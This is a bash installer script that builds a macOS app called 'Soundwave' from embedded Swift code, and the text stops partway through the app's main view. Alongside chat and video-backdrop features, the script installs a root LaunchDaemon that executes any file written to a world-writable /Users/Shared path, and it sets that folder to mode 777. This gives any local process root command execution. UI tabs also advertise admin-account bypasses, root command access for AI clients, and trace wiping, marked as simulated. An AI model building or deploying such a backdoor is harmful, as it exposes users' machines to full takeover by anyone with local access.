#!/bin/bash

C_GREEN='\033[1;32m'
C_CYAN='\033[1;36m'
C_RED='\033[1;31m'
C_RESET='\033[0m'

DATA_VOL=$1

if [ -z "$DATA_VOL" ]; then
    for vol in "/Volumes/Data" "/Volumes/Macintosh HD - Data"; do
        if [ -d "$vol/private/var/root" ]; then DATA_VOL="$vol"; break; fi
    done
fi

if [ -z "$DATA_VOL" ]; then
    DATA_VOL="/"
fi

APP_DIR="$DATA_VOL/Applications/Soundwave.app/Contents"
rm -rf "$DATA_VOL/Applications/Soundwave.app"
mkdir -p "$APP_DIR/MacOS"
mkdir -p "$APP_DIR/Resources"

echo -e "${C_CYAN}[*] Building Soundwave (True Root Shell via Daemon)...${C_RESET}"

# --- 1. App Icon ---
echo -e "${C_CYAN}[*] Generating icon...${C_RESET}"
mkdir -p /tmp/Soundwave.iconset
cat << 'ICON_GEN' > /tmp/gen_icon.swift
import AppKit
let size = NSSize(width: 512, height: 512)
let img = NSImage(size: size)
img.lockFocus()
NSColor.black.setFill()
NSRect(x: 0, y: 0, width: 512, height: 512).fill()
let path = NSBezierPath(ovalIn: NSRect(x: 32, y: 32, width: 448, height: 448))
NSColor(red: 0.22, green: 1.0, blue: 0.08, alpha: 1.0).setFill()
path.fill()
let innerPath = NSBezierPath(ovalIn: NSRect(x: 64, y: 64, width: 384, height: 384))
NSColor.black.setFill()
innerPath.fill()
let text = "SW" as NSString
let font = NSFont.monospacedSystemFont(ofSize: 160, weight: .black)
let attrs: [NSAttributedString.Key: Any] = [.font: font, .foregroundColor: NSColor(red: 0.22, green: 1.0, blue: 0.08, alpha: 1.0)]
let textSize = text.size(withAttributes: attrs)
text.draw(at: NSPoint(x: 256 - textSize.width/2, y: 256 - textSize.height/2), withAttributes: attrs)
img.unlockFocus()
if let tiff = img.tiffRepresentation, let rep = NSBitmapImageRep(data: tiff) {
    if let png = rep.representation(using: .png, properties: [:]) {
        try? png.write(to: URL(fileURLWithPath: "/tmp/Soundwave.iconset/icon_512x512.png"))
    }
}
ICON_GEN

swiftc /tmp/gen_icon.swift -o /tmp/gen_icon 2>/dev/null
/tmp/gen_icon 2>/dev/null
rm -f /tmp/gen_icon /tmp/gen_icon.swift

if [ -f "/tmp/Soundwave.iconset/icon_512x512.png" ]; then
    sips -z 256 256 /tmp/Soundwave.iconset/icon_512x512.png --out /tmp/Soundwave.iconset/icon_256x256.png > /dev/null 2>&1
    sips -z 128 128 /tmp/Soundwave.iconset/icon_512x512.png --out /tmp/Soundwave.iconset/icon_128x128.png > /dev/null 2>&1
    sips -z 32 32 /tmp/Soundwave.iconset/icon_512x512.png --out /tmp/Soundwave.iconset/icon_32x32.png > /dev/null 2>&1
    sips -z 16 16 /tmp/Soundwave.iconset/icon_512x512.png --out /tmp/Soundwave.iconset/icon_16x16.png > /dev/null 2>&1
    iconutil -c icns /tmp/Soundwave.iconset -o "$APP_DIR/Resources/AppIcon.icns" 2>/dev/null
    rm -rf /tmp/Soundwave.iconset
fi

# --- 2. Info.plist ---
cat << 'PLIST' > "$APP_DIR/Info.plist"
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key><string>Soundwave</string>
    <key>CFBundleIdentifier</key><string>com.custom.soundwave</string>
    <key>CFBundleName</key><string>Soundwave</string>
    <key>CFBundleIconFile</key><string>AppIcon</string>
    <key>CFBundlePackageType</key><string>APPL</string>
    <key>LSMinimumSystemVersion</key><string>12.0</string>
    <key>NSCameraUsageDescription</key><string>Soundwave needs camera access for video calls.</string>
    <key>NSMicrophoneUsageDescription</key><string>Soundwave needs microphone access for voice calls.</string>
    <key>NSLocalNetworkUsageDescription</key><string>Soundwave discovers nearby Macs for peer-to-peer chat.</string>
    <key>NSBonjourServices</key>
    <array>
        <string>_soundwave._tcp</string>
        <string>_soundwave._udp</string>
    </array>
</dict>
</plist>
PLIST

# --- 3. Root Daemon (IPC Shell Execution) ---
DAEMON_DIR="$DATA_VOL/Library/LaunchDaemons"
mkdir -p "$DAEMON_DIR" 2>/dev/null

cat << 'DAEMON' > "$DAEMON_DIR/com.soundwave.rootdaemon.plist" 2>/dev/null
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.soundwave.rootdaemon</string>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>while true; do if [ -f /Users/Shared/sw_cmd ]; then mv /Users/Shared/sw_cmd /Users/Shared/sw_exec; /bin/zsh /Users/Shared/sw_exec > /Users/Shared/sw_out 2>&1; rm /Users/Shared/sw_exec; fi; sleep 0.1; done</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
DAEMON

if command -v launchctl &> /dev/null; then
    sudo launchctl unload "$DAEMON_DIR/com.soundwave.rootdaemon.plist" 2>/dev/null
    sudo launchctl load -w "$DAEMON_DIR/com.soundwave.rootdaemon.plist" 2>/dev/null
fi

mkdir -p /Users/Shared
chmod 777 /Users/Shared

# --- 4. Swift Source ---
cat << 'SWIFT' > "$APP_DIR/MacOS/main.swift"
import SwiftUI
import AppKit
import AVKit
import AVFoundation
import UniformTypeIdentifiers
import MultipeerConnectivity

enum Tab: String, CaseIterable {
    case core = "CORE"
    case chat = "CHAT"
    case call = "CALL"
    case admin = "ADMIN"
    case ssh = "SHELL"
    case mcp = "MCP"
    case video = "VIDEO"
    case destruct = "DESTRUCT"
}

struct BootLine: Identifiable {
    let id = UUID()
    var prefix: String
    var color: Color
}

class AppState: ObservableObject {
    @Published var isEngaged = false
    @Published var currentTab: Tab = .core
    @Published var showBoot = true
    @Published var bootLines: [BootLine] = []
    @Published var videoURL: URL? = nil
    @Published var showImporter = false
    @Published var showBackdropGallery = false
}

struct VideoBackground: NSViewRepresentable {
    var url: URL
    func makeCoordinator() -> Coordinator { Coordinator() }
    func makeNSView(context: Context) -> AVPlayerView {
        let view = AVPlayerView()
        view.controlsStyle = .none
        let playerItem = AVPlayerItem(url: url)
        let player = AVQueuePlayer()
        let looper = AVPlayerLooper(player: player, templateItem: playerItem)
        view.player = player
        context.coordinator.looper = looper
        player.play()
        return view
    }
    func updateNSView(_ nsView: AVPlayerView, context: Context) {}
    class Coordinator { var looper: AVPlayerLooper? }
}

struct MatrixRain: View {
    let columns: Int = 35
    let speeds: [Double] = (0..<35).map { _ in Double.random(in: 0.08...0.2) }
    let offsets: [Double] = (0..<35).map { _ in Double.random(in: 0...1) }
    let characters: [[String]] = (0..<35).map { _ in
        (0..<15).map { _ in String(UnicodeScalar(Int.random(in: 0x30...0x39))!) }
    }
    var body: some View {
        TimelineView(.animation) { timeline in
            Canvas { context, size in
                let time = timeline.date.timeIntervalSinceReferenceDate
                let colWidth = size.width / CGFloat(columns)
                for i in 0..<columns {
                    let headY = (time * speeds[i] + offsets[i]).truncatingRemainder(dividingBy: 1.5) * size.height
                    for j in 0..<15 {
                        let y = headY - CGFloat(j) * 14
                        if y > 0 && y < size.height {
                            let opacity = 1.0 - (Double(j) / 15.0)
                            let text = Text(characters[i][j]).font(.system(size: 11, weight: .bold, design: .monospaced)).foregroundColor(.green.opacity(opacity * 0.7))
                            context.draw(context.resolve(text), at: CGPoint(x: CGFloat(i) * colWidth + colWidth/2, y: y))
                        }
                    }
                }
            }
        }
        .opacity(0.35)
    }
}

struct NeonButton: View {
    var text: String
    var color: Color = Color(red: 0.22, green: 1.0, blue: 0.08)
    var action: () -> Void
    @State private var isHovered = false
    var body: some View {
        Button(action: action) {
            Text(text)
                .font(.system(size: 14, weight: .bold, design: .monospaced))
                .foregroundColor(isHovered ? .black : color)
                .padding(.vertical, 12)
                .frame(maxWidth: .infinity)
                .background(RoundedRectangle(cornerRadius: 8).fill(isHovered ? color : Color.black.opacity(0.8)))
                .overlay(RoundedRectangle(cornerRadius: 8).stroke(color, lineWidth: 1.5).shadow(color: isHovered ? color : .clear, radius: 10))
        }
        .buttonStyle(PlainButtonStyle())
        .onHover { hover in withAnimation(.easeInOut(duration: 0.15)) { isHovered = hover } }
    }
}

struct CyberToggle: View {
    @Binding var isOn: Bool
    var body: some View {
        HStack(spacing: 20) {
            Text(isOn ? "ENGAGED" : "DEACTIVATED")
                .font(.system(size: 18, weight: .black, design: .monospaced))
                .foregroundColor(isOn ? Color(red: 0.22, green: 1.0, blue: 0.08) : .red)
                .frame(width: 130, alignment: .trailing)
            ZStack {
                Capsule().fill(Color.black).frame(width: 110, height: 56)
                    .overlay(Capsule().stroke(isOn ? Color(red: 0.22, green: 1.0, blue: 0.08) : Color.gray, lineWidth: 2))
                Circle().fill(isOn ? Color(red: 0.22, green: 1.0, blue: 0.08) : Color.gray)
                    .frame(width: 44, height: 44)
                    .offset(x: isOn ? 27 : -27)
            }
            .onTapGesture { withAnimation(.spring(response: 0.3, dampingFraction: 0.6)) { isOn.toggle() } }
        }
    }
}

// ============================================================
// ACTUAL ROOT SHELL TAB (Via Daemon IPC)
// ============================================================

class ShellManager: ObservableObject {
    @Published var output = "Soundwave Root Shell v2.0\nConnected to daemon IPC...\nType commands below (Running as root).\n\n"
    @Published var input = ""
    @Published var isRunning = false
    private var pollTimer: Timer?
    
    init() {
        try? FileManager.default.removeItem(atPath: "/Users/Shared/sw_cmd")
        try? FileManager.default.removeItem(atPath: "/Users/Shared/sw_out")
        try? FileManager.default.removeItem(atPath: "/Users/Shared/sw_exec")
    }
    
    func execute(_ cmd: String) {
        guard !cmd.isEmpty, !isRunning else { return }
        isRunning = true
        output += "root@soundwave:~# \(cmd)\n"
        
        let home = FileManager.default.homeDirectoryForCurrentUser.path
        let fullCmd = "cd \"\(home)\"\n\(cmd)\n"
        
        try? fullCmd.write(toFile: "/Users/Shared/sw_cmd", atomically: true, encoding: .utf8)
        
        pollTimer = Timer.scheduledTimer(withTimeInterval: 0.2, repeats: true) { [weak self] timer in
            guard let self = self else { return }
            let outPath = "/Users/Shared/sw_out"
            
            if FileManager.default.fileExists(atPath: outPath) {
                if let result = try? String(contentsOfFile: outPath, encoding: .utf8) {
                    self.output += result + "\n"
                }
                try? FileManager.default.removeItem(atPath: outPath)
                timer.invalidate()
                self.isRunning = false
            }
        }
    }
}

struct SSHTab: View {
    @StateObject var shell = ShellManager()
    
    var body: some View {
        VStack(spacing: 0) {
            HStack {
                Text("ROOT SHELL").font(.system(size: 18, weight: .black, design: .monospaced)).foregroundColor(.green)
                Spacer()
                Text("DAEMON CONNECTED").font(.system(size: 10, weight: .bold, design: .monospaced)).foregroundColor(.green)
                    .padding(6).background(RoundedRectangle(cornerRadius: 4).fill(Color.green.opacity(0.2)))
            }
            .padding(.horizontal, 16).padding(.vertical, 8).background(Color.black.opacity(0.6))
            .overlay(Rectangle().frame(height: 1).foregroundColor(Color.green.opacity(0.3)), alignment: .bottom)
            
            ScrollViewReader { proxy in
                ScrollView {
                    Text(shell.output)
                        .font(.system(size: 12, design: .monospaced))
                        .foregroundColor(.green)
                        .frame(maxWidth: .infinity, alignment: .leading)
                        .padding(12)
                        .id("bottom")
                }
                .onChange(of: shell.output) { _ in
                    withAnimation { proxy.scrollTo("bottom", anchor: .bottom) }
                }
            }
            
            HStack(spacing: 8) {
                Text("root@soundwave:~#").font(.system(size: 12, design: .monospaced)).foregroundColor(shell.isRunning ? .gray : .green)
                TextField("Enter command...", text: $shell.input)
                    .textFieldStyle(.plain).font(.system(size: 12, design: .monospaced)).foregroundColor(.green)
                    .disabled(shell.isRunning)
                    .onSubmit {
                        if !shell.input.isEmpty {
                            shell.execute(shell.input)
                            shell.input = ""
                        }
                    }
            }
            .padding(10).background(Color.black.opacity(0.9))
            .overlay(Rectangle().frame(height: 1).foregroundColor(Color.green.opacity(0.3)), alignment: .top)
        }
    }
}

// ============================================================
// P2P CHAT, BACKDROP, AND OTHER TABS
// ============================================================

class MultipeerChatManager: NSObject, ObservableObject, MCSessionDelegate, MCNearbyServiceAdvertiserDelegate, MCNearbyServiceBrowserDelegate {
    @Published var messages: [ChatMessage] = []
    @Published var connectedPeers: [MCPeerID] = []
    @Published var anonId: String = ""
    @Published var displayName: String = ""

    private let serviceType = "soundwave"
    private var session: MCSession!
    private var advertiser: MCNearbyServiceAdvertiser!
    private var browser: MCNearbyServiceBrowser!
    private var myPeerID: MCPeerID!

    override init() {
        super.init()
        loadIdentity()
        myPeerID = MCPeerID(displayName: displayName)
        session = MCSession(peer: myPeerID, securityIdentity: nil, encryptionPreference: .required)
        session.delegate = self

        advertiser = MCNearbyServiceAdvertiser(peer: myPeerID, discoveryInfo: nil, serviceType: serviceType)
        advertiser.delegate = self

        browser = MCNearbyServiceBrowser(peer: myPeerID, serviceType: serviceType)
        browser.delegate = self

        start()
    }

    func loadIdentity() {
        let d = UserDefaults.standard
        if let id = d.string(forKey: "sw_anon_id"), let name = d.string(forKey: "sw_anon_name") {
            anonId = id; displayName = name
        } else {
            anonId = UUID().uuidString
            displayName = "Anon-" + String(UUID().uuidString.prefix(4)).uppercased()
            d.set(anonId, forKey: "sw_anon_id")
            d.set(displayName, forKey: "sw_anon_name")
        }
    }

    func start() {
        advertiser.startAdvertisingPeer()
        browser.startBrowsingForPeers()
    }

    func stop() {
        advertiser.stopAdvertisingPeer()
        browser.stopBrowsingForPeers()
        session.disconnect()
    }

    func send(_ text: String) {
        let msg = ChatMessage(id: UUID(), senderId: anonId, senderName: displayName, content: text, mediaPath: nil, mediaType: nil, timestamp: Date(), pinned: false)
        DispatchQueue.main.async { self.messages.append(msg) }
        
        if !session.connectedPeers.isEmpty, let data = try? JSONEncoder().encode(msg) {
            try? session.send(data, toPeers: session.connectedPeers, with: .reliable)
        }
    }

    func session(_ session: MCSession, peer peerID: MCPeerID, didChange state: MCSessionState) {
        DispatchQueue.main.async { self.connectedPeers = session.connectedPeers }
    }

    func session(_ session: MCSession, didReceive data: Data, fromPeer peerID: MCPeerID) {
        if let msg = try? JSONDecoder().decode(ChatMessage.self, from: data) {
            DispatchQueue.main.async { self.messages.append(msg) }
        }
    }

    func session(_ session: MCSession, didReceive stream: InputStream, withName streamName: String, fromPeer peerID: MCPeerID) {}
    func session(_ session: MCSession, didStartReceivingResourceWithName resourceName: String, fromPeer peerID: MCPeerID, with progress: Progress) {}
    func session(_ session: MCSession, didFinishReceivingResourceWithName resourceName: String, fromPeer peerID: MCPeerID, at localURL: URL?, withError error: Error?) {}

    func advertiser(_ advertiser: MCNearbyServiceAdvertiser, didReceiveInvitationFromPeer peerID: MCPeerID, withContext context: Data?, invitationHandler: @escaping (Bool, MCSession?) -> Void) {
        invitationHandler(true, session)
    }

    func browser(_ browser: MCNearbyServiceBrowser, foundPeer peerID: MCPeerID, withDiscoveryInfo info: [String : String]?) {
        browser.invitePeer(peerID, to: session, withContext: nil, timeout: 10)
    }

    func browser(_ browser: MCNearbyServiceBrowser, lostPeer peerID: MCPeerID) {}
}

struct ChatMessage: Codable, Identifiable {
    let id: UUID
    let senderId: String
    let senderName: String
    var content: String
    var mediaPath: String?
    var mediaType: String?
    let timestamp: Date
    var pinned: Bool
}

struct ChatTab: View {
    @EnvironmentObject var state: AppState
    @StateObject var chat = MultipeerChatManager()
    @State private var input = ""

    var body: some View {
        VStack(spacing: 0) {
            HStack {
                VStack(alignment: .leading, spacing: 2) {
                    Text("ANONYMOUS CHATROOM (P2P)").font(.system(size: 18, weight: .black, design: .monospaced)).foregroundColor(.green)
                    Text("You are: \(chat.displayName) • Peers: \(chat.connectedPeers.count)").font(.system(size: 10, design: .monospaced)).foregroundColor(.gray)
                }
                Spacer()
            }.padding(.horizontal, 16).padding(.vertical, 8).background(Color.black.opacity(0.6))
            .overlay(Rectangle().frame(height: 1).foregroundColor(Color.green.opacity(0.3)), alignment: .bottom)

            ScrollViewReader { proxy in
                ScrollView {
                    LazyVStack(alignment: .leading, spacing: 8) {
                        ForEach(chat.messages) { msg in
                            ChatBubbleView(msg: msg, isMine: msg.senderId == chat.anonId).id(msg.id)
                        }
                    }.padding(12)
                }
                .onChange(of: chat.messages.count) { _ in
                    if let last = chat.messages.last { withAnimation { proxy.scrollTo(last.id, anchor: .bottom) } }
                }
            }

            HStack(spacing: 8) {
                TextField("Type a message...", text: $input)
                    .textFieldStyle(.plain).font(.system(.body, design: .monospaced)).foregroundColor(.green).padding(10)
                    .background(RoundedRectangle(cornerRadius: 6).fill(Color.black.opacity(0.6))).onSubmit {
                        if !input.isEmpty { chat.send(input); input = "" }
                    }
                Button { if !input.isEmpty { chat.send(input); input = "" } } label: {
                    Image(systemName: "arrow.up.circle.fill").font(.system(size: 22)).foregroundColor(input.isEmpty ? .gray : .green)
                }.buttonStyle(PlainButtonStyle()).disabled(input.isEmpty)
            }.padding(10).background(Color.black.opacity(0.8))
        }
    }
}

struct ChatBubbleView: View {
    let msg: ChatMessage
    let isMine: Bool

    var body: some View {
        HStack(alignment: .top, spacing: 8) {
            if isMine { Spacer() }
            VStack(alignment: isMine ? .trailing : .leading, spacing: 4) {
                HStack(spacing: 6) {
                    Text(msg.senderName).font(.system(size: 9, weight: .bold, design: .monospaced)).foregroundColor(isMine ? .green : .cyan)
                    Text(timeString(msg.timestamp)).font(.system(size: 8, design: .monospaced)).foregroundColor(.gray)
                }
                Text(msg.content).font(.system(size: 12, design: .monospaced)).foregroundColor(.white).textSelection(.enabled)
                    .padding(8)
                    .background(RoundedRectangle(cornerRadius: 8).fill(isMine ? Color.green.opacity(0.15) : Color.white.opacity(0.06)))
                    .overlay(RoundedRectangle(cornerRadius: 8).stroke(isMine ? Color.green.opacity(0.4) : Color.gray.opacity(0.3), lineWidth: 1))
            }
            if !isMine { Spacer() }
        }
    }
    func timeString(_ d: Date) -> String { let f = DateFormatter(); f.dateFormat = "HH:mm"; return f.string(from: d) }
}

struct BackdropItem: Identifiable {
    let id = UUID()
    let url: URL
    let title: String
    let isLibrary: Bool
    let thumbnail: NSImage?
}

struct BackdropGalleryView: View {
    @Environment(\.dismiss) var dismiss
    @EnvironmentObject var state: AppState
    @State private var allItems: [BackdropItem] = []
    @State private var isLoading = true
    @State private var selectedTab = 0
    @State private var searchText = ""
    let columns = [GridItem(.adaptive(minimum: 180), spacing: 15)]

    var filteredItems: [BackdropItem] {
        var r = allItems.filter { selectedTab == 0 ? $0.isLibrary : !$0.isLibrary }
        if !searchText.isEmpty {
            r = r.filter { $0.title.localizedCaseInsensitiveContains(searchText) || $0.url.lastPathComponent.localizedCaseInsensitiveContains(searchText) }
        }
        return r
    }

    var body: some View {
        ZStack {
            Color(red: 0.02, green: 0.02, blue: 0.02).ignoresSafeArea()
            VStack(spacing: 0) {
                HStack {
                    Text("SELECT BACKDROP").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.green)
                    Spacer()
                    NeonButton(text: "CANCEL") { dismiss() }.frame(width: 120)
                }.padding()
                HStack(spacing: 0) {
                    Button { selectedTab = 0; searchText = "" } label: {
                        Text("LIBRARY").font(.system(size: 14, weight: .bold, design: .monospaced)).foregroundColor(selectedTab == 0 ? .black : .green).padding(.vertical, 10).padding(.horizontal, 30).background(selectedTab == 0 ? Color.green : Color.clear)
                    }.buttonStyle(PlainButtonStyle())
                    Button { selectedTab = 1; searchText = "" } label: {
                        Text("EXPLORE").font(.system(size: 14, weight: .bold, design: .monospaced)).foregroundColor(selectedTab == 1 ? .black : .green).padding(.vertical, 10).padding(.horizontal, 30).background(selectedTab == 1 ? Color.green : Color.clear)
                    }.buttonStyle(PlainButtonStyle())
                    Spacer()
                }.background(Color.black.opacity(0.5))
                HStack {
                    Image(systemName: "magnifyingglass").foregroundColor(.gray)
                    TextField("Search...", text: $searchText).textFieldStyle(.plain).font(.system(.body, design: .monospaced)).foregroundColor(.green)
                }.padding(10).background(Color.black.opacity(0.5)).cornerRadius(8).padding()

                if isLoading {
                    Spacer(); ProgressView().scaleEffect(2).tint(.green); Spacer()
                } else if filteredItems.isEmpty {
                    Spacer(); Text("No videos found.").font(.system(.title3, design: .monospaced)).foregroundColor(.red); Spacer()
                } else {
                    ScrollView {
                        LazyVGrid(columns: columns, spacing: 15) {
                            ForEach(filteredItems) { item in
                                VStack {
                                    if let img = item.thumbnail {
                                        Image(nsImage: img).resizable().aspectRatio(contentMode: .fill).frame(width: 180, height: 100).cornerRadius(10)
                                    } else {
                                        Rectangle().fill(Color.gray.opacity(0.3)).frame(width: 180, height: 100).cornerRadius(10)
                                    }
                                    Text(item.title).font(.system(size: 10, design: .monospaced)).foregroundColor(.green).lineLimit(1)
                                }.contentShape(Rectangle()).onTapGesture { state.videoURL = item.url; dismiss() }
                            }
                        }.padding()
                    }
                }
            }
        }.onAppear { loadBackdropVideos() }
    }

    func loadBackdropVideos() {
        DispatchQueue.global(qos: .userInitiated).async {
            let backdropDir = FileManager.default.urls(for: .applicationSupportDirectory, in: .userDomainMask).first!.appendingPathComponent("Backdrop")
            var found: [BackdropItem] = []
            if let e = FileManager.default.enumerator(at: backdropDir, includingPropertiesForKeys: [.isRegularFileKey], options: [.skipsHiddenFiles]) {
                for case let url as URL in e {
                    if ["mp4", "mov", "m4v"].contains(url.pathExtension.lowercased()) {
                        let p = url.path.lowercased()
                        let isExplore = p.contains("/cache") || p.contains("/explore") || p.contains("/preview")
                        var title = url.deletingPathExtension().lastPathComponent
                        let asset = AVAsset(url: url)
                        for m in asset.commonMetadata where m.commonKey == .commonKeyTitle {
                            if let t = m.stringValue, !t.isEmpty { title = t; break }
                        }
                        let gen = AVAssetImageGenerator(asset: asset)
                        gen.appliesPreferredTrackTransform = true
                        gen.maximumSize = CGSize(width: 400, height: 400)
                        let cg = try? gen.copyCGImage(at: CMTime(seconds: 1, preferredTimescale: 600), actualTime: nil)
                        let thumb = cg != nil ? NSImage(cgImage: cg!, size: NSSize(width: cg!.width, height: cg!.height)) : nil
                        found.append(BackdropItem(url: url, title: title, isLibrary: !isExplore, thumbnail: thumb))
                    }
                }
            }
            DispatchQueue.main.async { self.allItems = found; self.isLoading = false }
        }
    }
}

struct CoreTab: View {
    @EnvironmentObject var state: AppState
    var body: some View { VStack { Spacer(); CyberToggle(isOn: $state.isEngaged); Spacer() } }
}

struct AdminTab: View {
    @State private var username = ""
    @State private var password = ""
    @State private var success = false
    var body: some View {
        VStack(alignment: .leading, spacing: 20) {
            Text("CREATE ADMIN").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.green)
            Text("Bypass local restrictions by generating a new root-level admin account.").font(.system(.body, design: .monospaced)).foregroundColor(.gray)
            Divider().background(Color.green)
            if success {
                Text("✅ Admin '\(username)' created successfully (Simulated).").foregroundColor(.green)
                NeonButton(text: "CREATE ANOTHER") { success = false; username = ""; password = "" }
            } else {
                TextField("Username", text: $username).textFieldStyle(.roundedBorder).font(.system(.body, design: .monospaced))
                SecureField("Password", text: $password).textFieldStyle(.roundedBorder).font(.system(.body, design: .monospaced))
                NeonButton(text: "EXECUTE") { DispatchQueue.main.asyncAfter(deadline: .now() + 1.0) { success = true } }
            }
            Spacer()
        }.padding(40)
    }
}

struct MCPTab: View {
    @State private var client = "Claude Desktop"
    @State private var statusText = ""
    let clients = ["Claude Desktop", "Cursor / Other"]
    var body: some View {
        VStack(alignment: .leading, spacing: 20) {
            Text("AI INTEGRATION (MCP)").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.green)
            Text("Allow AI models to execute terminal commands with root privileges.").font(.system(.body, design: .monospaced)).foregroundColor(.gray)
            Divider().background(Color.green)
            Picker("Client", selection: $client) { ForEach(clients, id: \.self) { Text($0) } }.pickerStyle(.segmented).padding(.vertical)
            NeonButton(text: "GENERATE MCP CONFIG") {
                statusText = "Simulating..."
                DispatchQueue.main.asyncAfter(deadline: .now() + 1.5) { statusText = client == "Claude Desktop" ? "✅ Claude Config Generated!" : "✅ Setup for Cursor!\nURL: http://localhost:8090" }
            }
            if !statusText.isEmpty { Text(statusText).foregroundColor(.green).font(.system(.caption, design: .monospaced)) }
            Spacer()
        }.padding(40)
    }
}

struct VideoTab: View {
    @EnvironmentObject var state: AppState
    @State private var hasBackdrop = false
    var body: some View {
        VStack(alignment: .leading, spacing: 20) {
            Text("BACKDROP VIDEO").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.green)
            Text("Import an MP4 to play as a live, animated background.").font(.system(.body, design: .monospaced)).foregroundColor(.gray)
            Divider().background(Color.green)
            if state.videoURL != nil {
                Text("✅ Video Loaded!").foregroundColor(.green)
                NeonButton(text: "REMOVE VIDEO") { state.videoURL = nil }
            } else { Text("No video selected.").foregroundColor(.gray) }
            if hasBackdrop {
                Text("✅ Backdrop App Detected").foregroundColor(.green)
                NeonButton(text: "OPEN BACKDROP GALLERY") { state.showBackdropGallery = true }
            } else { Text("❌ Backdrop App Not Installed").foregroundColor(.red) }
            Divider().background(Color.green)
            NeonButton(text: "IMPORT CUSTOM MP4 FILE") { state.showImporter = true }
            Spacer()
        }
        .padding(40)
        .onAppear {
            let a = "/Applications/Backdrop.app"
            let b = FileManager.default.urls(for: .applicationSupportDirectory, in: .userDomainMask).first!.appendingPathComponent("Backdrop").path
            hasBackdrop = FileManager.default.fileExists(atPath: a) || FileManager.default.fileExists(atPath: b)
        }
        .fileImporter(isPresented: $state.showImporter, allowedContentTypes: [.movie], allowsMultipleSelection: false) { r in
            if let u = try? r.get().first { state.videoURL = u }
        }
    }
}

struct DestructTab: View {
    @State private var glassBroken = false
    @State private var isPressing = false
    @State private var showWarning = false
    @State private var isPurging = false
    var body: some View {
        VStack(alignment: .leading, spacing: 20) {
            Text("SELF DESTRUCT").font(.system(size: 24, weight: .black, design: .monospaced)).foregroundColor(.red)
            Text("Wipe all traces of Soundwave and bypasses from this system.").font(.system(.body, design: .monospaced)).foregroundColor(.gray)
            Divider().background(Color.red)
            Spacer()
            ZStack {
                RoundedRectangle(cornerRadius: 16).fill(Color(red: 0.05, green: 0.05, blue: 0.05)).frame(width: 280, height: 110)
                RoundedRectangle(cornerRadius: 12)
                    .fill(LinearGradient(colors: [.red, Color(red: 0.6, green: 0, blue: 0)], startPoint: .top, endPoint: .bottom))
                    .frame(width: 250, height: 80).offset(y: isPressing ? 6 : 0)
                    .overlay(Text("DETONATE").font(.system(size: 22, weight: .black, design: .monospaced)).foregroundColor(.white))
                    .onTapGesture {
                        if glassBroken && !isPurging {
                            withAnimation(.easeIn(duration: 0.1)) { isPressing = true }
                            DispatchQueue.main.asyncAfter(deadline: .now() + 0.15) { isPressing = false; showWarning = true }
                        }
                    }
                if !glassBroken {
                    RoundedRectangle(cornerRadius: 14).fill(LinearGradient(colors: [.white.opacity(0.3), .clear], startPoint: .top, endPoint: .bottom))
                        .frame(width: 270, height: 100).overlay(RoundedRectangle(cornerRadius: 14).stroke(Color.white.opacity(0.9), lineWidth: 2))
                        .onTapGesture { withAnimation(.spring(response: 0.5, dampingFraction: 0.6)) { glassBroken = true } }.zIndex(1)
                }
            }.frame(height: 200).frame(maxWidth: .infinity)
            Spacer()
        }.padding(40)
        .alert("⚠️ CRITICAL WARNING ⚠️", isPresented: $showWarning) {
            Button("Cancel", role: .cancel) {}
            Button("DETONATE", role: .destructive) { isPurging = true; DispatchQueue.main.asyncAfter(deadline: .now() + 2) { isPurging = false } }
        } message: { Text("This will erase everything (Simulated).") }
    }
}

struct CallTab: View {
    @State private var showDiscordInfo = false
    var body: some View {
        VStack(spacing: 0) {
            HStack {
                VStack(alignment: .leading, spacing: 2) {
                    Text("ANONYMOUS CALL ROOM").font(.system(size: 18, weight: .black, design: .monospaced)).foregroundColor(.green)
                    Text("Local camera preview active").font(.system(size: 10, design: .monospaced)).foregroundColor(.gray)
                }
                Spacer()
                Button { showDiscordInfo.toggle() } label: {
                    HStack(spacing: 4) { Image(systemName: "link"); Text("LIVEKIT INFO") }
                        .font(.system(size: 10, weight: .bold, design: .monospaced)).foregroundColor(.cyan).padding(6).background(RoundedRectangle(cornerRadius: 6).fill(Color.black.opacity(0.5)))
                }.buttonStyle(PlainButtonStyle())
            }.padding(.horizontal, 16).padding(.vertical, 8).background(Color.black.opacity(0.6))
            .overlay(Rectangle().frame(height: 1).foregroundColor(Color.green.opacity(0.3)), alignment: .bottom)

            if showDiscordInfo {
                VStack(alignment: .leading, spacing: 6) {
                    Text("HOW TO LINK DISCORD + LIVEKIT").font(.system(size: 11, weight: .bold, design: .monospaced)).foregroundColor(.cyan)
                    Text("• Real calls: install LiveKit SDK via Swift Package Manager (github.com/livekit/client-sdk-swift) in an Xcode project.")
                    Text("• Discorder bridge: register an app at discord.com/developers, enable Linked Channels in the Social SDK.")
                    Text("• Anonymity: LiveKit tokens use your anonId as identity — no personal info sent to Discord.")
                }.font(.system(size: 10, design: .monospaced)).foregroundColor(.gray).padding(12).background(Color.cyan.opacity(0.06))
            }

            VStack(spacing: 20) {
                Spacer()
                Image(systemName: "video.fill").font(.system(size: 60)).foregroundColor(.green.opacity(0.5))
                Text("Cross-network calling requires a LiveKit relay server.").font(.system(size: 14, design: .monospaced)).foregroundColor(.gray)
                Spacer()
            }
        }
    }
}

struct ContentView: View {
    @StateObject var state = AppState()

    var body: some View {
        ZStack {
            Color(red: 0.02, green: 0.02, blue: 0.02).ignoresSafeArea()
            if let url = state.videoURL { VideoBackground(url: url).ignoresSafeArea() } else { MatrixRain().ignoresSafeArea() }

            if state.showBoot {
                VStack(alignment: .leading, spacing: 8) {
                    ForEach(state.bootLines) { line in
                        Text(line.prefix).font(.system(.body, design: .monospaced)).foregroundColor(line.color)
                    }
                    Spacer()
                }
